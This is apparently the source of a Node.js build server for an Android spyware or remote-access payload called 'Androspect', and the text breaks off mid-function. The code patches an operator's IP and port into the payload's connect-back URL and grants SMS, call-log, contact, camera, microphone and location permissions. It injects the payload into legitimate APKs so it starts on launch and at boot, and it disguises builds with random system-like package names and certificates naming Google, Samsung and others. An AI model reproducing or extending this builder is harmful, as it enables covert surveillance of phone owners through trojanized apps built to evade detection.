// Androspect Build Server
// Handles real APK payload generation via HTTP API
// Runs alongside the Vite dev server on port 3001
//
// Phase 3: apksigner v2/v3, zipalign, register-agnostic smali patching
// Phase 3.5: Dynamic manifest permission patching
// Phase 4: APK binding (decompile, inject, merge, rebuild)
// Phase 6: Signing key rotation, package name randomization

const http = require('http');
const { exec, spawn } = require('child_process');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = 3001;
const FACTORY = (() => {
  // 0. Explicit environment variable override from Tauri supervisor
  if (process.env.FACTORY_DIR && fs.existsSync(process.env.FACTORY_DIR)) {
    return process.env.FACTORY_DIR;
  }
  // 1. Sibling Factory directory (standard layout: ../Factory)
  const rel = path.join(__dirname, '..', 'Factory');
  if (fs.existsSync(rel)) return rel;
  // 2. Direct Factory subfolder: ./Factory
  const sub = path.join(__dirname, 'Factory');
  if (fs.existsSync(sub)) return sub;
  // 3. Bundled resource layout with _up_: ../_up_/Factory
  const up1 = path.join(__dirname, '..', '_up_', 'Factory');
  if (fs.existsSync(up1)) return up1;
  const up2 = path.join(__dirname, '..', '..', '_up_', 'Factory');
  if (fs.existsSync(up2)) return up2;
  // 4. Current working directory
  const cwdFactory = path.join(process.cwd(), 'Factory');
  if (fs.existsSync(cwdFactory)) return cwdFactory;
  const cwdUp = path.join(process.cwd(), '_up_', 'Factory');
  if (fs.existsSync(cwdUp)) return cwdUp;
  return rel;
})();

// Automatically prepend bundled platform-tools and build-tools to PATH so child processes always locate adb/zipalign/apksigner
(() => {
  const localPlatformTools = path.join(FACTORY, 'platform-tools');
  const localBuildTools = path.join(FACTORY, 'build-tools', '35.0.0');
  const additions = [];
  if (fs.existsSync(localPlatformTools)) additions.push(localPlatformTools);
  if (fs.existsSync(localBuildTools)) additions.push(localBuildTools);
  if (additions.length > 0) {
    process.env.PATH = `${additions.join(';')};${process.env.PATH || ''}`;
  }
})();
const ANDROSPECT_SRC = path.join(FACTORY, 'Androspect');
const APKTOOL_JAR = path.join(FACTORY, 'apktool.jar');
const SIGN_JAR = path.join(FACTORY, 'sign.jar');

// Output directory: automatically resolve user's real Downloads/Androspect folder on any device
function getDownloadsDir() {
  const home = process.env.USERPROFILE || process.env.HOME || '';
  if (process.platform === 'win32') {
    // 1. Standard Downloads folder
    if (home) {
      const std = path.join(home, 'Downloads');
      if (fs.existsSync(std)) return std;
      // 2. OneDrive-redirected Downloads
      const oneDrive = path.join(home, 'OneDrive', 'Downloads');
      if (fs.existsSync(oneDrive)) return oneDrive;
    }
    // 3. HOMEDRIVE + HOMEPATH fallback
    if (process.env.HOMEDRIVE && process.env.HOMEPATH) {
      const hp = path.join(process.env.HOMEDRIVE, process.env.HOMEPATH, 'Downloads');
      if (fs.existsSync(hp)) return hp;
    }
  } else if (home) {
    const std = path.join(home, 'Downloads');
    if (fs.existsSync(std)) return std;
  }
  return home ? path.join(home, 'Downloads') : path.join(__dirname, '..', 'Output');
}

const OUTPUT_DIR = (() => {
  const dl = getDownloadsDir();
  const androspectDir = path.join(dl, 'Androspect');
  try {
    fs.mkdirSync(androspectDir, { recursive: true });
    return androspectDir;
  } catch (e) {
    return dl;
  }
})();
const IOSOCKET_SMALI = path.join(ANDROSPECT_SRC, 'smali', 'androspect', 'mine', 'king', 'androspect', 'IOSocket.smali');
const MANIFEST_PATH = path.join(ANDROSPECT_SRC, 'AndroidManifest.xml');
const MANIFEST_BACKUP = path.join(ANDROSPECT_SRC, 'AndroidManifest.xml.bak');
const APK_NAME = 'unsigned.apk';
const SIGNED_APK_NAME = 'Androspect.s.apk';
const TEMP_DIR = path.join(FACTORY, '_bind_temp');

// Zipalign path — search multiple locations for the embedded binary
const ZIPALIGN_PATH = (() => {
  // 1. Direct in Factory/
  const direct = process.platform === 'win32'
    ? path.join(FACTORY, 'zipalign.exe')
    : path.join(FACTORY, 'zipalign');
  if (fs.existsSync(direct)) return direct;

  // 2. In Factory/build-tools/<version>/
  const buildToolsBase = path.join(FACTORY, 'build-tools');
  if (fs.existsSync(buildToolsBase)) {
    try {
      const versions = fs.readdirSync(buildToolsBase)
        .filter(d => fs.statSync(path.join(buildToolsBase, d)).isDirectory())
        .sort()
        .reverse();
      for (const ver of versions) {
        const candidate = path.join(buildToolsBase, ver,
          process.platform === 'win32' ? 'zipalign.exe' : 'zipalign');
        if (fs.existsSync(candidate)) return candidate;
      }
    } catch (e) {}
  }

  // 3. Fallback to the direct path (may not exist, handled gracefully)
  return direct;
})();

// Old package info for randomization
const OLD_PKG = 'androspect.mine.king.androspect';
const OLD_PKG_PATH = 'androspect/mine/king/androspect';

// All possible permissions the payload can use
const ALL_PERMISSIONS = [
  'android.permission.INTERNET',
  'android.permission.ACCESS_NETWORK_STATE',
  'android.permission.WAKE_LOCK',
  'android.permission.FOREGROUND_SERVICE',
  'android.permission.FOREGROUND_SERVICE_SPECIAL_USE',
  'android.permission.FOREGROUND_SERVICE_MICROPHONE',
  'android.permission.FOREGROUND_SERVICE_CAMERA',
  'android.permission.FOREGROUND_SERVICE_LOCATION',
  'android.permission.POST_NOTIFICATIONS',
  'android.permission.RECEIVE_BOOT_COMPLETED',
  'android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS',
  'android.permission.CAMERA',
  'android.permission.ACCESS_FINE_LOCATION',
  'android.permission.ACCESS_COARSE_LOCATION',
  'android.permission.ACCESS_BACKGROUND_LOCATION',
  'android.permission.RECORD_AUDIO',
  'android.permission.MODIFY_AUDIO_SETTINGS',
  'android.permission.READ_SMS',
  'android.permission.SEND_SMS',
  'android.permission.READ_CALL_LOG',
  'android.permission.READ_PHONE_STATE',
  'android.permission.READ_CONTACTS',
  'android.permission.READ_MEDIA_IMAGES',
  'android.permission.READ_MEDIA_VIDEO',
  'android.permission.READ_MEDIA_AUDIO',
  'android.permission.READ_EXTERNAL_STORAGE',
  'android.permission.WRITE_EXTERNAL_STORAGE',
  'android.permission.MANAGE_EXTERNAL_STORAGE',
];

function log(msg) {
  console.log(`[build-server] ${msg}`);
}

// Send SSE event (safe — will not throw if response already ended)
function sendEvent(res, event, data) {
  if (res.writableEnded || res.finished) return;
  try {
    res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`);
  } catch (e) {
    // Response already closed by client
  }
}

// Execute a command with real-time streaming output and return a promise
function runCommand(cmd, cwd, onOutput) {
  return new Promise((resolve, reject) => {
    log(`Running: ${cmd}`);

    const child = spawn(cmd, [], {
      cwd: cwd || FACTORY,
      windowsHide: true,
      env: process.env,
      shell: true,
    });

    let stdout = '';
    let stderr = '';

    child.stdout.on('data', (d) => {
      const str = d.toString();
      stdout += str;
      if (onOutput) {
        str.split('\n').forEach(line => {
          if (line.trim()) onOutput(line.trim());
        });
      }
    });

    child.stderr.on('data', (d) => {
      const str = d.toString();
      stderr += str;
      if (onOutput) {
        str.split('\n').forEach(line => {
          if (line.trim()) onOutput(line.trim());
        });
      }
    });

    child.on('error', (err) => {
      reject({ error: err.message, stdout, stderr });
    });

    child.on('close', (code) => {
      if (code === 0) {
        resolve({ stdout, stderr });
      } else {
        reject({
          error: stderr || stdout || `Command failed with code ${code}`,
          stdout,
          stderr,
        });
      }
    });
  });
}

// Check if a command exists on the system
function commandExists(cmd) {
  try {
    require('child_process').execSync(
      process.platform === 'win32' ? `where ${cmd}` : `which ${cmd}`,
      { stdio: 'ignore' }
    );
    return true;
  } catch { return false; }
}

// Check for local ADB in Factory/platform-tools
function findLocalAdb() {
  const localAdb = path.join(FACTORY, 'platform-tools', 'adb.exe');
  if (fs.existsSync(localAdb)) return localAdb;
  return null;
}

// Check for local apksigner in Factory/build-tools or Factory/
function findLocalApksigner() {
  // 1. Direct Factory/apksigner.jar
  const directJar = path.join(FACTORY, 'apksigner.jar');
  if (fs.existsSync(directJar)) return directJar;

  // 2. Factory/build-tools/<version>/lib/apksigner.jar or apksigner.bat
  const buildToolsBase = path.join(FACTORY, 'build-tools');
  if (fs.existsSync(buildToolsBase)) {
    try {
      const versions = fs.readdirSync(buildToolsBase)
        .filter(d => fs.statSync(path.join(buildToolsBase, d)).isDirectory())
        .sort()
        .reverse();
      for (const ver of versions) {
        const jar = path.join(buildToolsBase, ver, 'lib', 'apksigner.jar');
        if (fs.existsSync(jar)) return jar;
        const bat = path.join(buildToolsBase, ver, 'apksigner.bat');
        if (fs.existsSync(bat)) return bat;
      }
    } catch (e) {}
  }
  return null;
}

function getApksignerCommand() {
  const local = findLocalApksigner();
  if (local) {
    if (local.endsWith('.jar')) {
      return `java -jar "${local}"`;
    }
    return `"${local}"`;
  }
  if (commandExists('apksigner')) {
    return 'apksigner';
  }
  return null;
}

// ============================================================
// Phase 3: Register-agnostic smali patching
// ============================================================
function findIOSocketSmali(smaliRoot) {
  // 1. Direct standard path
  const std = path.join(smaliRoot, 'androspect', 'mine', 'king', 'androspect', 'IOSocket.smali');
  if (fs.existsSync(std)) return std;

  // 2. Search recursively in smaliRoot
  function search(dir) {
    if (!fs.existsSync(dir)) return null;
    try {
      const entries = fs.readdirSync(dir, { withFileTypes: true });
      for (const entry of entries) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          const found = search(full);
          if (found) return found;
        } else if (entry.name === 'IOSocket.smali') {
          return full;
        }
      }
    } catch (e) {}
    return null;
  }
  return search(smaliRoot);
}

function getCurrentPackage(manifestPath) {
  if (!fs.existsSync(manifestPath)) return OLD_PKG;
  const manifest = fs.readFileSync(manifestPath, 'utf8');
  const match = manifest.match(/package="([^"]+)"/);
  return match ? match[1] : OLD_PKG;
}

function modifySmali(ip, port) {
  const smaliRoot = path.join(ANDROSPECT_SRC, 'smali');
  const targetSmali = findIOSocketSmali(smaliRoot);
  if (!targetSmali || !fs.existsSync(targetSmali)) {
    throw new Error(`IOSocket.smali not found in ${smaliRoot}`);
  }

  let content = fs.readFileSync(targetSmali, 'utf8');

  // Register-agnostic pattern — survives recompilation
  const regex = /const-string ([vp]\d+), "http:\/\/[^"]*\?model="/;
  const match = content.match(regex);

  if (!match) {
    throw new Error('Could not find IOSocket URL pattern in smali file. '
      + 'The register or string format may have changed after recompilation. '
      + 'Manually check IOSocket.smali for the http URL line.');
  }

  const register = match[1];
  const replacement = `const-string ${register}, "http://${ip}:${port}?model="`;
  content = content.replace(regex, replacement);

  fs.writeFileSync(targetSmali, content, 'utf8');
  log(`Patched IOSocket.smali at ${targetSmali}: register=${register}, ip=${ip}, port=${port}`);
  return register;
}

// ============================================================
// Phase 3.5: Dynamic manifest permission patching
// ============================================================
function patchManifestPermissions(selectedPermissions) {
  // Backup original manifest
  if (!fs.existsSync(MANIFEST_BACKUP)) {
    fs.copyFileSync(MANIFEST_PATH, MANIFEST_BACKUP);
  } else {
    // Always start from the original
    fs.copyFileSync(MANIFEST_BACKUP, MANIFEST_PATH);
  }

  let manifest = fs.readFileSync(MANIFEST_PATH, 'utf8');

  // Remove permissions that are NOT in the selected list
  ALL_PERMISSIONS.forEach(perm => {
    if (!selectedPermissions.includes(perm)) {
      const regex = new RegExp(
        `\\s*<uses-permission\\s+android:name="${perm.replace(/\./g, '\\.')}"[^/]*/?>`,
        'g'
      );
      manifest = manifest.replace(regex, '');
    }
  });

  // Remove camera features if camera not selected
  if (!selectedPermissions.includes('android.permission.CAMERA')) {
    manifest = manifest.replace(
      /\s*<uses-feature\s+android:name="android\.hardware\.camera[^"]*"[^/]*\/?>/g,
      ''
    );
  }

  fs.writeFileSync(MANIFEST_PATH, manifest, 'utf8');
  return true;
}

function restoreManifest() {
  if (fs.existsSync(MANIFEST_BACKUP)) {
    fs.copyFileSync(MANIFEST_BACKUP, MANIFEST_PATH);
  }
}

// ============================================================
// Phase 6.1: Signing key rotation — generate fresh keystore per build
// ============================================================
async function generateKeystore(outputPath) {
  const orgs = ['Google LLC', 'Samsung Electronics', 'Meta Platforms',
                'Microsoft Corp', 'Spotify AB', 'Netflix Inc'];
  const org = orgs[Math.floor(Math.random() * orgs.length)];
  const alias = 'release_' + Date.now().toString(36);
  const pass = crypto.randomBytes(12).toString('hex');

  const cmd = `keytool -genkey -v -keystore "${outputPath}" `
    + `-alias ${alias} -keyalg RSA -keysize 2048 -validity 10000 `
    + `-storepass ${pass} -keypass ${pass} `
    + `-dname "CN=Android,OU=Mobile,O=${org},L=Mountain View,ST=CA,C=US" `
    + `-noprompt`;

  await runCommand(cmd);
  return { alias, pass };
}

// ============================================================
// Phase 6.2: Package name randomization
// ============================================================
function randomPackageName() {
  const prefixes = ['com', 'org', 'net', 'io'];
  const words = ['system', 'service', 'update', 'helper', 'sync', 'cloud',
                 'config', 'manager', 'core', 'data', 'util', 'app'];
  const prefix = prefixes[Math.floor(Math.random() * prefixes.length)];
  const w1 = words[Math.floor(Math.random() * words.length)];
  const w2 = words[Math.floor(Math.random() * words.length)];
  return `${prefix}.android.${w1}.${w2}`;
}

function randomizePackageName(smaliRoot, manifestPath) {
  const newPkg = randomPackageName();
  const newPkgPath = newPkg.replace(/\./g, '/');
  const fromPkg = getCurrentPackage(manifestPath);
  const fromPkgPath = fromPkg.replace(/\./g, '/');

  // 1. Update AndroidManifest.xml
  let manifest = fs.readFileSync(manifestPath, 'utf8');
  manifest = manifest.replace(
    new RegExp(fromPkg.replace(/\./g, '\\.'), 'g'),
    newPkg
  );
  fs.writeFileSync(manifestPath, manifest, 'utf8');

  // 2. Rename smali directory
  const smaliDirs = fs.readdirSync(smaliRoot)
    .filter(d => d.startsWith('smali') && fs.statSync(path.join(smaliRoot, d)).isDirectory());

  for (const sDir of smaliDirs) {
    const oldDir = path.join(smaliRoot, sDir, fromPkgPath);
    const newDir = path.join(smaliRoot, sDir, newPkgPath);
    if (fs.existsSync(oldDir)) {
      fs.mkdirSync(path.dirname(newDir), { recursive: true });
      fs.renameSync(oldDir, newDir);
      cleanEmptyDirs(path.join(smaliRoot, sDir));
    }

    // 3. Update ALL class references in ALL .smali files
    replaceInAllFiles(path.join(smaliRoot, sDir), '.smali', fromPkgPath, newPkgPath);
  }

  // 4. Update apktool.yml if it references the package
  const apktoolYml = path.join(smaliRoot, 'apktool.yml');
  if (fs.existsSync(apktoolYml)) {
    let yml = fs.readFileSync(apktoolYml, 'utf8');
    yml = yml.replace(new RegExp(fromPkg.replace(/\./g, '\\.'), 'g'), newPkg);
    fs.writeFileSync(apktoolYml, yml, 'utf8');
  }

  return { newPkg, fromPkg };
}

function restorePackageName(smaliRoot, manifestPath, currentPkg, targetPkg = OLD_PKG) {
  if (!currentPkg || currentPkg === targetPkg) return;
  const currentPkgPath = currentPkg.replace(/\./g, '/');
  const targetPkgPath = targetPkg.replace(/\./g, '/');

  const smaliDirs = fs.readdirSync(smaliRoot)
    .filter(d => d.startsWith('smali') && fs.statSync(path.join(smaliRoot, d)).isDirectory());

  for (const sDir of smaliDirs) {
    const oldDir = path.join(smaliRoot, sDir, currentPkgPath);
    const newDir = path.join(smaliRoot, sDir, targetPkgPath);
    if (fs.existsSync(oldDir)) {
      fs.mkdirSync(path.dirname(newDir), { recursive: true });
      fs.renameSync(oldDir, newDir);
      cleanEmptyDirs(path.join(smaliRoot, sDir));
    }
    replaceInAllFiles(path.join(smaliRoot, sDir), '.smali', currentPkgPath, targetPkgPath);
  }

  if (fs.existsSync(manifestPath)) {
    let manifest = fs.readFileSync(manifestPath, 'utf8');
    manifest = manifest.replace(
      new RegExp(currentPkg.replace(/\./g, '\\.'), 'g'),
      targetPkg
    );
    fs.writeFileSync(manifestPath, manifest, 'utf8');
  }

  const apktoolYml = path.join(smaliRoot, 'apktool.yml');
  if (fs.existsSync(apktoolYml)) {
    let yml = fs.readFileSync(apktoolYml, 'utf8');
    yml = yml.replace(new RegExp(currentPkg.replace(/\./g, '\\.'), 'g'), targetPkg);
    fs.writeFileSync(apktoolYml, yml, 'utf8');
  }
}

function replaceInAllFiles(dir, extension, search, replace) {
  if (!fs.existsSync(dir)) return;
  const entries = fs.readdirSync(dir, { withFileTypes: true });
  for (const entry of entries) {
    const fullPath = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      replaceInAllFiles(fullPath, extension, search, replace);
    } else if (entry.name.endsWith(extension)) {
      let content = fs.readFileSync(fullPath, 'utf8');
      if (content.includes(search)) {
        content = content.split(search).join(replace);
        fs.writeFileSync(fullPath, content, 'utf8');
      }
    }
  }
}

function cleanEmptyDirs(dir) {
  if (!fs.existsSync(dir)) return;
  try {
    const entries = fs.readdirSync(dir);
    if (entries.length === 0) {
      fs.rmdirSync(dir);
      cleanEmptyDirs(path.dirname(dir));
    }
  } catch (e) {}
}

function copyRecursive(src, dst) {
  if (!fs.existsSync(src)) return;
  fs.mkdirSync(dst, { recursive: true });
  const entries = fs.readdirSync(src, { withFileTypes: true });
  for (const entry of entries) {
    const srcPath = path.join(src, entry.name);
    const dstPath = path.join(dst, entry.name);
    if (entry.isDirectory()) {
      copyRecursive(srcPath, dstPath);
    } else {
      fs.copyFileSync(srcPath, dstPath);
    }
  }
}

// ============================================================
// Phase 4: APK Binding
// ============================================================
function mergeManifest(manifestPath, bindMethod, selectedPermissions, tempDir) {
  let manifest = fs.readFileSync(manifestPath, 'utf8');

  const permissions = selectedPermissions || ALL_PERMISSIONS;

  // Inject permissions (only if not already present)
  permissions.forEach(perm => {
    if (!manifest.includes(perm)) {
      manifest = manifest.replace(
        '<application',
        `<uses-permission android:name="${perm}"/>\n    <application`
      );
    }
  });

  // Add tools namespace if missing
  if (!manifest.includes('xmlns:tools=')) {
    manifest = manifest.replace(
      'xmlns:android=',
      'xmlns:tools="http://schemas.android.com/tools"\n    xmlns:android='
    );
  }

  // Add networkSecurityConfig for cleartext HTTP (socket.io)
  if (!manifest.includes('networkSecurityConfig')) {
    manifest = manifest.replace(
      '<application',
      '<application android:networkSecurityConfig="@xml/network_security_config"'
    );
    const xmlDir = path.join(tempDir, 'res', 'xml');
    fs.mkdirSync(xmlDir, { recursive: true });
    fs.writeFileSync(path.join(xmlDir, 'network_security_config.xml'),
      '<?xml version="1.0" encoding="utf-8"?>\n'
      + '<network-security-config>\n'
      + '  <base-config cleartextTrafficPermitted="true">\n'
      + '    <trust-anchors><certificates src="system"/></trust-anchors>\n'
      + '  </base-config>\n'
      + '</network-security-config>', 'utf8');
  }

  // Inject service with ALL foreground service types
  if (!manifest.includes('androspect.mine.king.androspect.MainService')) {
    manifest = manifest.replace(
      '</application>',
      `    <service android:name="androspect.mine.king.androspect.MainService"
            android:enabled="true" android:exported="false"
            android:foregroundServiceType="specialUse|microphone|camera|location"/>
        </application>`
    );
  }

  // Inject receiver (BOOT method)
  if (bindMethod === 'BOOT' &&
      !manifest.includes('androspect.mine.king.androspect.MyReceiver')) {
    manifest = manifest.replace(
      '</application>',
      `    <receiver android:name="androspect.mine.king.androspect.MyReceiver"
            android:enabled="true" android:exported="false">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
            </intent-filter>
        </receiver>
        </application>`
    );
  }

  // ACTIVITY method: inject service start into the target's launcher activity
  if (bindMethod === 'ACTIVITY') {
    const launcherMatch = manifest.match(
      /<activity[^>]*android:name="([^"]+)"[^>]*>[\s\S]*?MAIN[\s\S]*?LAUNCHER[\s\S]*?<\/activity>/
    );

    if (launcherMatch) {
      let activityClass = launcherMatch[1];
      const pkgMatch = manifest.match(/package="([^"]+)"/);
      if (pkgMatch && activityClass.startsWith('.')) {
        activityClass = pkgMatch[1] + activityClass;
      }

      const activitySmaliPath = activityClass.replace(/\./g, '/');
      let activitySmaliFile = null;
      for (const sDir of fs.readdirSync(tempDir).filter(d => d.startsWith('smali'))) {
        const candidate = path.join(tempDir, sDir, activitySmaliPath + '.smali');
        if (fs.existsSync(candidate)) {
          activitySmaliFile = candidate;
          break;
        }
      }

      if (activitySmaliFile) {
        let actSmali = fs.readFileSync(activitySmaliFile, 'utf8');
        const serviceStartSmali = `
    # --- Androspect payload start ---
    new-instance v0, Landroid/content/Intent;
    const-class v1, Landrospect/mine/king/androspect/MainService;
    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
    invoke-virtual {p0, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    # --- Androspect payload end ---`;

        const onCreateRegex = /(\.method[^]*?onCreate[^]*?invoke-super[^]*?\n)/;
        if (actSmali.match(onCreateRegex)) {
          actSmali = actSmali.replace(onCreateRegex, '$1' + serviceStartSmali + '\n');
          actSmali = actSmali.replace(
            /(\.method[^]*?onCreate[^]*?)\.locals (\d+)/,
            (match, prefix, count) => `${prefix}.locals ${Math.max(parseInt(count) + 2, 4)}`
          );
          fs.writeFileSync(activitySmaliFile, actSmali, 'utf8');
        }
      }
    }

    // Always add boot receiver as fallback for ACTIVITY method
    if (!manifest.includes('androspect.mine.king.androspect.MyReceiver')) {
      manifest = manifest.replace(
        '</application>',
        `    <receiver android:name="androspect.mine.king.androspect.MyReceiver"
              android:enabled="true" android:exported="false">
              <intent-filter>
                  <action android:name="android.intent.action.BOOT_COMPLETED"/>
              </intent-filter>
          </receiver>
          </application>`
      );
    }
  }

  fs.writeFileSync(manifestPath, manifest, 'utf8');
}

async function handleBindBuild(res, ip, port, bindMethod, targetApkPath, selectedPermissions) {
  // Step B0: Validate target APK
  sendEvent(res, 'step', { step: 'B0', text: 'Validating target APK...' });
  if (!fs.existsSync(targetApkPath)) {
    sendEvent(res, 'error', { step: 'B0', text: `Target APK not found: ${targetApkPath}` });
    sendEvent(res, 'build_failed', { message: 'Target APK not found' });
    return false;
  }
  sendEvent(res, 'done', { step: 'B0', text: '[Done]' });

  // Step B1: Decompile target APK
  sendEvent(res, 'step', { step: 'B1', text: 'Decompiling target APK...' });

  if (fs.existsSync(TEMP_DIR)) {
    fs.rmSync(TEMP_DIR, { recursive: true });
  }

  const decompileCmd = `java -jar "${APKTOOL_JAR}" d "${targetApkPath}" -o "${TEMP_DIR}" -f`;
  try {
    await runCommand(decompileCmd, null, (line) => {
      sendEvent(res, 'output', { text: `  ${line}` });
    });
  } catch (e) {
    sendEvent(res, 'error', { step: 'B1', text: `Decompile failed: ${e.stderr || e}` });
    sendEvent(res, 'build_failed', { message: 'Cannot decompile target APK. It may be a split APK or App Bundle.' });
    return false;
  }
  sendEvent(res, 'done', { step: 'B1', text: '[Done]' });

  // Step B2: Detect multi-dex and find injection target
  sendEvent(res, 'step', { step: 'B2', text: 'Analyzing target structure...' });

  const smaliDirs = fs.readdirSync(TEMP_DIR)
    .filter(d => d.startsWith('smali') && fs.statSync(path.join(TEMP_DIR, d)).isDirectory())
    .sort();

  // Check for library conflicts
  for (const dir of smaliDirs) {
    const ioDir = path.join(TEMP_DIR, dir, 'io', 'socket');
    const okhttpDir = path.join(TEMP_DIR, dir, 'okhttp3');
    if (fs.existsSync(ioDir)) fs.rmSync(ioDir, { recursive: true });
    if (fs.existsSync(okhttpDir)) fs.rmSync(okhttpDir, { recursive: true });
  }

  // For multi-dex APKs, inject into the LAST smali dir
  const injectDir = smaliDirs.length > 1
    ? smaliDirs[smaliDirs.length - 1]
    : 'smali';

  sendEvent(res, 'output', {
    text: `  Detected ${smaliDirs.length} dex file(s), injecting into: ${injectDir}`
  });
  sendEvent(res, 'done', { step: 'B2', text: '[Done]' });

  // Step B3: Inject payload smali into target
  sendEvent(res, 'step', { step: 'B3', text: 'Injecting payload smali...' });

  const payloadDirs = ['androspect', 'io', 'okhttp3', 'okio'];
  for (const dir of payloadDirs) {
    const src = path.join(ANDROSPECT_SRC, 'smali', dir);
    const dst = path.join(TEMP_DIR, injectDir, dir);
    if (fs.existsSync(src)) {
      copyRecursive(src, dst);
    }
  }
  sendEvent(res, 'done', { step: 'B3', text: '[Done]' });

  // Step B4: Patch IOSocket.smali with IP:PORT
  sendEvent(res, 'step', { step: 'B4', text: `Patching IOSocket with ${ip}:${port}...` });
  const targetIOSocket = path.join(TEMP_DIR, injectDir, 'androspect', 'mine', 'king',
                                    'androspect', 'IOSocket.smali');
  if (fs.existsSync(targetIOSocket)) {
    let smaliContent = fs.readFileSync(targetIOSocket, 'utf8');
    const regex = /const-string ([vp]\d+), "http:\/\/[^"]*\?model="/;
    const match = smaliContent.match(regex);
    if (match) {
      const register = match[1];
      smaliContent = smaliContent.replace(regex,
        `const-string ${register}, "http://${ip}:${port}?model="`);
      fs.writeFileSync(targetIOSocket, smaliContent, 'utf8');
      sendEvent(res, 'done', { step: 'B4', text: `[Done] (register: ${register})` });
    } else {
      sendEvent(res, 'error', { step: 'B4', text: 'IOSocket URL pattern not found!' });
      sendEvent(res, 'build_failed', { message: 'Smali patching failed' });
      return false;
    }
  }

  // Step B5: Merge permissions + components into target manifest
  sendEvent(res, 'step', { step: 'B5', text: 'Merging permissions into manifest...' });
  mergeManifest(path.join(TEMP_DIR, 'AndroidManifest.xml'), bindMethod, selectedPermissions, TEMP_DIR);
  sendEvent(res, 'done', { step: 'B5', text: '[Done]' });

  // Step B6: Rebuild bound APK
  sendEvent(res, 'step', { step: 'B6', text: 'Rebuilding bound APK...' });
  const buildCmd = `java -jar "${APKTOOL_JAR}" b "${TEMP_DIR}" --use-aapt2 -o "${path.join(OUTPUT_DIR, APK_NAME)}"`;
  try {
    await runCommand(buildCmd, null, (line) => {
      sendEvent(res, 'output', { text: `  ${line}` });
    });
  } catch (e) {
    sendEvent(res, 'error', { step: 'B6',
      text: `Rebuild failed: ${e.stderr || e}. Try a simpler target APK.` });
    sendEvent(res, 'build_failed', { message: e.stderr || 'Rebuild failed' });
    return false;
  }
  sendEvent(res, 'done', { step: 'B6', text: '[Done]' });

  // Cleanup temp
  try { fs.rmSync(TEMP_DIR, { recursive: true, force: true }); } catch (e) {}
  return true;
}

// ============================================================
// Main build handler
// ============================================================
async function handleBuild(req, res, params) {
  const ip = params.ip;
  const port = params.port || '42474';
  const selectedPermissions = params.permissions || ALL_PERMISSIONS;
  const shouldRandomize = params.randomizePackage !== false;

  if (!ip) {
    res.writeHead(400, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'IP address is required' }));
    return;
  }

  // Disable socket timeouts so long build steps are never interrupted
  if (req.socket) {
    req.socket.setTimeout(0);
    req.socket.setNoDelay(true);
    req.socket.setKeepAlive(true, 3000);
  }

  // Set up SSE
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache, no-transform',
    'Connection': 'keep-alive',
    'X-Accel-Buffering': 'no',
    'Access-Control-Allow-Origin': '*',
  });

  // Heartbeat ping every 2.5 seconds to prevent browser/Webview2 connection timeouts
  const heartbeat = setInterval(() => {
    if (res.writableEnded || res.finished) {
      clearInterval(heartbeat);
      return;
    }
    sendEvent(res, 'ping', { ts: Date.now() });
  }, 2500);

  res.on('close', () => {
    clearInterval(heartbeat);
  });

  let randomizedPkg = null;
  const cleanupAndRestore = () => {
    if (randomizedPkg) {
      try {
        restorePackageName(ANDROSPECT_SRC, path.join(ANDROSPECT_SRC, 'AndroidManifest.xml'), randomizedPkg, OLD_PKG);
      } catch (e) {}
    }
    restoreManifest();
  };

  try {
    // Handle bind build vs simple build
    if (params.bind && params.targetApk) {
      const bindOk = await handleBindBuild(res, ip, port, params.bindMethod, params.targetApk, selectedPermissions);
      if (!bindOk) {
        clearInterval(heartbeat);
        res.end();
        return;
      }
    } else {
      // Step 0: Patch manifest with selected permissions only
      sendEvent(res, 'step', {
        step: 0,
        text: `Configuring permissions (${selectedPermissions.length} selected)...`
      });
      patchManifestPermissions(selectedPermissions);
      sendEvent(res, 'done', { step: 0, text: '[Done]' });

      // Step 1: Modify IOSocket.smali
      sendEvent(res, 'step', { step: 1, text: `Modifying IOSocket.smali with ${ip}:${port}...` });
      try {
        const register = modifySmali(ip, port);
        sendEvent(res, 'done', { step: 1, text: `[Done] (register: ${register})` });
      } catch (e) {
        sendEvent(res, 'error', { step: 1, text: `Failed to modify smali: ${e.message}` });
        sendEvent(res, 'build_failed', { message: e.message });
        cleanupAndRestore();
        res.end();
        return;
      }

      // Step 1.5: Randomize package name
      if (shouldRandomize) {
        sendEvent(res, 'step', { step: '1.5', text: 'Randomizing package name...' });
        try {
          const resPkg = randomizePackageName(ANDROSPECT_SRC,
            path.join(ANDROSPECT_SRC, 'AndroidManifest.xml'));
          randomizedPkg = resPkg.newPkg;
          sendEvent(res, 'done', { step: '1.5', text: `[Done] → ${randomizedPkg}` });
        } catch (e) {
          sendEvent(res, 'output', { text: `  Warning: Package randomization failed (${e.message}), continuing...` });
        }
      }
    }

    // Ensure Output directory exists
    if (!fs.existsSync(OUTPUT_DIR)) {
      fs.mkdirSync(OUTPUT_DIR, { recursive: true });
    }

    // Step 2: Clear stale apktool framework cache
    sendEvent(res, 'step', { step: 2, text: 'Clearing apktool framework cache...' });
    try {
      await runCommand(`java -jar "${APKTOOL_JAR}" empty-framework-dir`);
      sendEvent(res, 'done', { step: 2, text: '[Done]' });
    } catch (e) {
      sendEvent(res, 'output', { text: '  Warning: Could not clear framework cache (continuing)' });
    }

    // Step 3: Build APK with apktool (skip if bind already built it)
    if (!params.bind || !params.targetApk) {
      sendEvent(res, 'step', { step: 3, text: 'Building APK with apktool...' });
      const apktoolCmd = `java -jar "${APKTOOL_JAR}" b "${ANDROSPECT_SRC}" --use-aapt2 -o "${path.join(OUTPUT_DIR, APK_NAME)}"`;
      sendEvent(res, 'cmd', { text: `  ${apktoolCmd}` });

      try {
        await runCommand(apktoolCmd, null, (line) => {
          sendEvent(res, 'output', { text: `  ${line}` });
        });
        sendEvent(res, 'done', { step: 3, text: '[Done]' });
      } catch (e) {
        const rawErr = e.stderr || e.error || e.message || '';
        const isDefender = rawErr.includes('virus or potentially unwanted software') || rawErr.includes('Operation did not complete successfully');
        if (isDefender) {
          sendEvent(res, 'output', { text: '' });
